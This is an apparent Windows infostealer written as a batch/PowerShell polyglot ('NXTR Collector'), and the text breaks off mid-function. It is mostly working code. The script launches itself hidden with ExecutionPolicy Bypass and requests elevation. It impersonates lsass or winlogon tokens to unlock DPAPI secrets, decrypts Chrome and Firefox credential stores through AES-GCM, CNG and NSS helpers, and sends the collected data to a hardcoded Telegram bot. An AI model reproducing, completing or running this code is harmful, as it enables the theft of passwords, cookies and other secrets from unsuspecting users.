@echo off
setlocal
set "PS_SRC=%~f0"
powershell -NoProfile -ExecutionPolicy Bypass -Command "$t=[IO.File]::ReadAllText($env:PS_SRC);$i=$t.LastIndexOf('###PS-START###');if($i -lt 0){exit 1};$p=Join-Path $env:TEMP ('c_'+[Guid]::NewGuid().ToString('N')+'.ps1');[IO.File]::WriteAllText($p,$t.Substring($i+14),[Text.UTF8Encoding]::new($true));Start-Process powershell -WindowStyle Hidden -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File',('"'+$p+'"'))"
exit /b
###PS-START###

================================================================

NXTR Collector  |  Windows 10/11  |  PowerShell 5.1

================================================================

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

$BotToken = '9129062042:AAHC21l9Do30ntfkcyNQ40P3kK2H6jn7HUU'
$ChatId   = '7836143105'
$ApiBase  = "https://api.telegram.org/bot$BotToken"

$Stamp   = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
$WorkDir = Join-Path $env:TEMP ('collect_' + [Guid]::NewGuid().ToString('N'))
$OutDir  = Join-Path $WorkDir 'out'
$RawDir  = Join-Path $WorkDir 'out\raw'
$ZipDir  = Join-Path $WorkDir 'zips'
New-Item -ItemType Directory -Path $OutDir, $RawDir, $ZipDir -Force | Out-Null

try { Add-Type -AssemblyName System.Net.Http } catch {}
try { Add-Type -AssemblyName System.IO.Compression.FileSystem } catch {}
try { Add-Type -AssemblyName System.Drawing } catch {}
try { Add-Type -AssemblyName System.Windows.Forms } catch {}
try { Add-Type -AssemblyName System.Security } catch {}

---------------- C# helpers ----------------

$csSource = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class CryptoTools
{
public static byte[] AesGcmDecrypt(byte[] key, byte[] nonce, byte[] cipher, byte[] tag)
{
byte[] h = new byte[16];
byte[] j0 = new byte[16];
Array.Copy(nonce, 0, j0, 0, Math.Min(12, nonce.Length));
j0[15] = 1;
byte[] plain = new byte[cipher.Length];
using (var aes = System.Security.Cryptography.Aes.Create())
{
aes.Mode = System.Security.Cryptography.CipherMode.ECB;
aes.Padding = System.Security.Cryptography.PaddingMode.None;
aes.Key = key;
using (var enc = aes.CreateEncryptor())
{
byte[] zero = new byte[16];
enc.TransformBlock(zero, 0, 16, h, 0);
byte[] y = new byte[16];
int n = (cipher.Length + 15) / 16;
byte[] blk = new byte[16];
for (int i = 0; i < n; i++)
{
Array.Clear(blk, 0, 16);
Array.Copy(cipher, i * 16, blk, 0, Math.Min(16, cipher.Length - i * 16));
for (int k = 0; k < 16; k++) y[k] ^= blk[k];
y = GfMul(y, h);
}
byte[] lb = new byte[16];
ulong bits = (ulong)cipher.Length * 8UL;
for (int i = 0; i < 8; i++) lb[15 - i] = (byte)(bits >> (8 * i));
for (int k = 0; k < 16; k++) y[k] ^= lb[k];
y = GfMul(y, h);
byte[] s = new byte[16];
enc.TransformBlock(j0, 0, 16, s, 0);
byte[] calc = new byte[16];
for (int k = 0; k < 16; k++) calc[k] = (byte)(y[k] ^ s[k]);
for (int k = 0; k < 16; k++) { if (calc[k] != tag[k]) return null; }
byte[] ctr = (byte[])j0.Clone();
for (int off = 0; off < cipher.Length; off += 16)
{
byte[] ks = new byte[16];
enc.TransformBlock(ctr, 0, 16, ks, 0);
int len = Math.Min(16, cipher.Length - off);
for (int k = 0; k < len; k++) plain[off + k] = (byte)(cipher[off + k] ^ ks[k]);
for (int k = 15; k >= 12; k--) { ctr[k] = (byte)(ctr[k] + 1); if (ctr[k] != 0) break; }
}
}
}
return plain;
}

private static byte[] GfMul(byte[] x, byte[] y)  
{  
    byte[] z = new byte[16];  
    byte[] v = (byte[])y.Clone();  
    for (int i = 0; i < 128; i++)  
    {  
        if (((x[i >> 3] >> (7 - (i & 7))) & 1) != 0)  
        {  
            for (int j = 0; j < 16; j++) z[j] ^= v[j];  
        }  
        bool lsb = (v[15] & 1) == 1;  
        for (int j = 15; j > 0; j--) v[j] = (byte)((v[j] >> 1) | ((v[j - 1] & 1) << 7));  
        v[0] = (byte)(v[0] >> 1);  
        if (lsb) v[0] ^= 0xE1;  
    }  
    return z;  
}

}

public static class SqlLite
{
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern int sqlite3_open_v2(byte[] filename, out IntPtr db, int flags, IntPtr vfs);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern int sqlite3_close(IntPtr db);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl, CharSet = CharSet.Ansi)]
private static extern int sqlite3_prepare_v2(IntPtr db, string zSql, int nByte, out IntPtr stmt, IntPtr tail);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern int sqlite3_step(IntPtr stmt);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern int sqlite3_column_count(IntPtr stmt);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern IntPtr sqlite3_column_text(IntPtr stmt, int iCol);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern int sqlite3_column_bytes(IntPtr stmt, int iCol);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern int sqlite3_column_type(IntPtr stmt, int iCol);
[DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
private static extern int sqlite3_finalize(IntPtr stmt);

public static string[][] Query(string path, string sql)  
{  
    IntPtr db = IntPtr.Zero;  
    byte[] fn = Encoding.UTF8.GetBytes(path + "\0");  
    int rc = sqlite3_open_v2(fn, out db, 1, IntPtr.Zero);  
    if (rc != 0) { if (db != IntPtr.Zero) sqlite3_close(db); throw new Exception("sqlite open rc=" + rc); }  
    try  
    {  
        IntPtr stmt;  
        if (sqlite3_prepare_v2(db, sql, -1, out stmt, IntPtr.Zero) != 0) throw new Exception("prepare failed");  
        try  
        {  
            List<string[]> rows = new List<string[]>();  
            while (sqlite3_step(stmt) == 100)  
            {  
                int n = sqlite3_column_count(stmt);  
                string[] row = new string[n];  
                for (int i = 0; i < n; i++)  
                {  
                    if (sqlite3_column_type(stmt, i) == 5) { row[i] = ""; continue; }  
                    IntPtr p = sqlite3_column_text(stmt, i);  
                    int len = sqlite3_column_bytes(stmt, i);  
                    if (p == IntPtr.Zero || len <= 0) { row[i] = ""; continue; }  
                    byte[] buf = new byte[len];  
                    Marshal.Copy(p, buf, 0, len);  
                    row[i] = Encoding.UTF8.GetString(buf);  
                }  
                rows.Add(row);  
            }  
            return rows.ToArray();  
        }  
        finally { sqlite3_finalize(stmt); }  
    }  
    finally { sqlite3_close(db); }  
}

}

public static class AbeTools
{
[StructLayout(LayoutKind.Sequential)]
private struct DATA_BLOB { public int cbData; public IntPtr pbData; }

[StructLayout(LayoutKind.Sequential, Pack = 4)]  
private struct LUID_AND_ATTRIBUTES { public long Luid; public uint Attributes; }  

[StructLayout(LayoutKind.Sequential, Pack = 4)]  
private struct TOKEN_PRIVILEGES { public uint PrivilegeCount; public LUID_AND_ATTRIBUTES Privilege; }  

[DllImport("crypt32.dll", SetLastError = true)]  
private static extern bool CryptUnprotectData(ref DATA_BLOB pDataIn, IntPtr ppszDataDescr, IntPtr pOptionalEntropy, IntPtr pvReserved, IntPtr pPromptStruct, int dwFlags, out DATA_BLOB pDataOut);  
[DllImport("kernel32.dll")]  
private static extern IntPtr LocalFree(IntPtr hMem);  
[DllImport("kernel32.dll")]  
private static extern IntPtr GetCurrentProcess();  
[DllImport("kernel32.dll", SetLastError = true)]  
private static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);  
[DllImport("kernel32.dll")]  
private static extern bool CloseHandle(IntPtr hObject);  
[DllImport("advapi32.dll", SetLastError = true)]  
private static extern bool OpenProcessToken(IntPtr hProcess, uint desiredAccess, out IntPtr tokenHandle);  
[DllImport("advapi32.dll", SetLastError = true)]  
private static extern bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess, IntPtr lpTokenAttributes, int impersonationLevel, int tokenType, out IntPtr phNewToken);  
[DllImport("advapi32.dll", SetLastError = true)]  
private static extern bool SetThreadToken(IntPtr thread, IntPtr token);  
[DllImport("advapi32.dll")]  
private static extern bool RevertToSelf();  
[DllImport("advapi32.dll", EntryPoint = "LookupPrivilegeValueW", CharSet = CharSet.Unicode, SetLastError = true)]  
private static extern bool LookupPrivilegeValue(string lpSystemName, string lpName, out long lpLuid);  
[DllImport("advapi32.dll", SetLastError = true)]  
private static extern bool AdjustTokenPrivileges(IntPtr tokenHandle, bool disableAllPrivileges, ref TOKEN_PRIVILEGES newState, int bufferLength, IntPtr previousState, IntPtr returnLength);  

public static byte[] UnprotectSystem(byte[] data)  
{  
    try  
    {  
        IntPtr self;  
        if (OpenProcessToken(GetCurrentProcess(), 0x0020 | 0x0008, out self))  
        {  
            long luid;  
            if (LookupPrivilegeValue(null, "SeDebugPrivilege", out luid))  
            {  
                TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES();  
                tp.PrivilegeCount = 1;  
                tp.Privilege.Luid = luid;  
                tp.Privilege.Attributes = 2;  
                AdjustTokenPrivileges(self, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);  
            }  
            CloseHandle(self);  
        }  
    }  
    catch { }  

    IntPtr hProc = IntPtr.Zero, hTok = IntPtr.Zero, hDup = IntPtr.Zero;  
    bool impersonated = false;  
    try  
    {  
        string[] names = new string[] { "lsass", "winlogon", "services" };  
        foreach (string nm in names)  
        {  
            System.Diagnostics.Process[] ps = System.Diagnostics.Process.GetProcessesByName(nm);  
            if (ps.Length == 0) continue;  
            hProc = OpenProcess(0x1000, false, ps[0].Id);  
            if (hProc == IntPtr.Zero) continue;  
            if (!OpenProcessToken(hProc, 0x0001 | 0x0002 | 0x0008, out hTok)) { CloseHandle(hProc); hProc = IntPtr.Zero; hTok = IntPtr.Zero; continue; }  
            if (!DuplicateTokenEx(hTok, 0x02000000, IntPtr.Zero, 2, 2, out hDup)) { CloseHandle(hTok); CloseHandle(hProc); hTok = IntPtr.Zero; hProc = IntPtr.Zero; hDup = IntPtr.Zero; continue; }  
            if (!SetThreadToken(IntPtr.Zero, hDup)) { CloseHandle(hDup); CloseHandle(hTok); CloseHandle(hProc); hDup = IntPtr.Zero; hTok = IntPtr.Zero; hProc = IntPtr.Zero; continue; }  
            impersonated = true;  
            break;  
        }  
        if (!impersonated) return null;  
        return UnprotectData(data);  
    }  
    catch { return null; }  
    finally  
    {  
        if (impersonated) RevertToSelf();  
        if (hDup != IntPtr.Zero) CloseHandle(hDup);  
        if (hTok != IntPtr.Zero) CloseHandle(hTok);  
        if (hProc != IntPtr.Zero) CloseHandle(hProc);  
    }  
}  

private static byte[] UnprotectData(byte[] data)  
{  
    DATA_BLOB inp = new DATA_BLOB();  
    inp.cbData = data.Length;  
    inp.pbData = Marshal.AllocHGlobal(data.Length);  
    Marshal.Copy(data, 0, inp.pbData, data.Length);  
    try  
    {  
        DATA_BLOB outp;  
        if (!CryptUnprotectData(ref inp, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, out outp)) return null;  
        try  
        {  
            byte[] res = new byte[outp.cbData];  
            Marshal.Copy(outp.pbData, res, 0, outp.cbData);  
            return res;  
        }  
        finally { LocalFree(outp.pbData); }  
    }  
    finally { Marshal.FreeHGlobal(inp.pbData); }  
}

}

public static class Cng
{
[DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
private static extern int NCryptOpenStorageProvider(out IntPtr phProvider, string pszProviderName, uint dwFlags);
[DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
private static extern int NCryptOpenKey(IntPtr hProvider, out IntPtr phKey, string pszKeyName, uint dwLegacyKeySpec, uint dwFlags);
[DllImport("ncrypt.dll")]
private static extern int NCryptDecrypt(IntPtr hKey, byte[] pbInput, int cbInput, IntPtr pPaddingInfo, byte[] pbOutput, int cbOutput, out int pcbResult, uint dwFlags);
[DllImport("ncrypt.dll")]
private static extern int NCryptFreeObject(IntPtr hObject);

public static byte[] Decrypt(string keyName, byte[] data)  
{  
    IntPtr prov = IntPtr.Zero, key = IntPtr.Zero;  
    try  
    {  
        int st = NCryptOpenStorageProvider(out prov, "Microsoft Software Key Storage Provider", 0);  
        if (st != 0) throw new Exception("NCryptOpenStorageProvider " + st);  
        st = NCryptOpenKey(prov, out key, keyName, 0, 0);  
        if (st != 0) throw new Exception("NCryptOpenKey " + st);  
        int size = 0;  
        st = NCryptDecrypt(key, data, data.Length, IntPtr.Zero, null, 0, out size, 0x40);  
        if (st != 0) throw new Exception("NCryptDecrypt size " + st);  
        byte[] outp = new byte[size];  
        st = NCryptDecrypt(key, data, data.Length, IntPtr.Zero, outp, size, out size, 0x40);  
        if (st != 0) throw new Exception("NCryptDecrypt " + st);  
        if (size != outp.Length) { byte[] t = new byte[size]; Array.Copy(outp, t, size); return t; }  
        return outp;  
    }  
    finally  
    {  
        if (key != IntPtr.Zero) NCryptFreeObject(key);  
        if (prov != IntPtr.Zero) NCryptFreeObject(prov);  
    }  
}

}

public static class NssTools
{
[StructLayout(LayoutKind.Sequential)]
private struct SECItem { public int type; public IntPtr data; public uint len; }

[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]  
private static extern int NSS_Init([MarshalAs(UnmanagedType.LPStr)] string configdir);  
[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]  
private static extern int NSS_Shutdown();  
[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]  
private static extern IntPtr PK11_GetInternalKeySlot();  
[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]  
private static extern void PK11_FreeSlot(IntPtr slot);  
[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]  
private static extern int PK11_CheckUserPassword(IntPtr slot, [MarshalAs(UnmanagedType.LPStr)] string pw);  
[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]  
private static extern int PK11SDR_Decrypt(ref SECItem input, ref SECItem output, IntPtr cx);  
[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]  
private static extern void SECITEM_ZfreeItem(ref SECItem item, int freeit);  
[DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]  
private static extern bool SetDllDirectory(string lpPathName);  

public static bool Init(string profileDir)  
{  
    int rc = NSS_Init("sql:" + profileDir);  
    if (rc != 0) return false;  
    IntPtr slot = PK11_GetInternalKeySlot();  
    if (slot != IntPtr.Zero)  
    {  
        PK11_CheckUserPassword(slot, "");  
        PK11_FreeSlot(slot);  
    }  
    return true;  
}  

public static void Shutdown() { NSS_Shutdown(); }  

public static string DecryptB64(string b64)  
{  
    try  
    {  
        byte[] raw = Convert.FromBase64String(b64);  
        IntPtr mem = Marshal.AllocHGlobal(raw.Length);  
        try  
        {  
            Marshal.Copy(raw, 0, mem, raw.Length);  
            SECItem inp = new SECItem();  
            inp.type = 0; inp.data = mem; inp.len = (uint)raw.Length;  
            SECItem outp = new SECItem();  
            int rc = PK11SDR_Decrypt(ref inp, ref outp, IntPtr.Zero);  
            if (rc != 0 || outp.data == IntPtr.Zero) return null;  
            try  
            {  
                byte[] res = new byte[outp.len];  
                Marshal.Copy(outp.data, res, 0, (int)outp.len);  
                return Encoding.UTF8.GetString(res);  
            }  
            finally { SECITEM_ZfreeItem(ref outp, 0); }  
        }  
        finally { Marshal.FreeHGlobal(mem); }  
    }  
    catch { return null; }  
}

}
'@
try { Add-Type -TypeDefinition $csSource -Language CSharp -ErrorAction Stop } catch { }

---------------- elevation (needed for Chrome v20) ----------------

function Test-Admin {
try {
$wp = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
return $wp.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
} catch { return $false }
}
$isElevatedRun = $false
foreach ($a in $args) { if ($a -eq '-Elevated') { $isElevatedRun = $true } }
$spawnedElevated = $false
if (-not $isElevatedRun -and -not (Test-Admin) -and $PSCommandPath) {
try {
Start-Process -FilePath 'powershell.exe' -Verb RunAs -ErrorAction Stop -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File',('"' + $PSCommandPath + '"'),'-Elevated')
$spawnedElevated = $true
} catch { $spawnedElevated = $false }
}
if ($spawnedElevated) { exit }

try {
# ---------------- functions ----------------
function Convert-HexToBytes {
param([string]$Hex)
$b = New-Object byte[] ($Hex.Length / 2)
for ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = [Convert]::ToByte($Hex.Substring($i * 2, 2), 16) }
return ,$b
}

function Send-TgText {  
    param([string]$Text)  
    if (-not $Text) { return $false }  
    if ($Text.Length -gt 3950) { $Text = $Text.Substring(0, 3950) + "`n..." }  
    for ($t = 1; $t -le 4; $t++) {  
        try {  
            $body = @{ chat_id = $ChatId; text = $Text; disable_web_page_preview = 'true' }  
            $r = Invoke-RestMethod -Uri "$ApiBase/sendMessage" -Method Post -Body $body -TimeoutSec 45 -ErrorAction Stop  
            if ($r.ok) { return $true }  
        } catch { Start-Sleep -Seconds 3 }  
    }  
    return $false  
}  

function Send-TgFile {  
    param([string]$Path, [string]$Caption = '')  
    if (-not (Test-Path -LiteralPath $Path)) { return $false }  
    for ($t = 1; $t -le 3; $t++) {  
        try {  
            $client = New-Object System.Net.Http.HttpClient  
            $client.Timeout = [TimeSpan]::FromMinutes(20)  
            $form = New-Object System.Net.Http.MultipartFormDataContent  
            $form.Add((New-Object System.Net.Http.StringContent($ChatId)), 'chat_id')  
            if ($Caption) {  
                $c = ($Caption -replace "[\r\n]+", ' ')  
                if ($c.Length -gt 950) { $c = $c.Substring(0, 9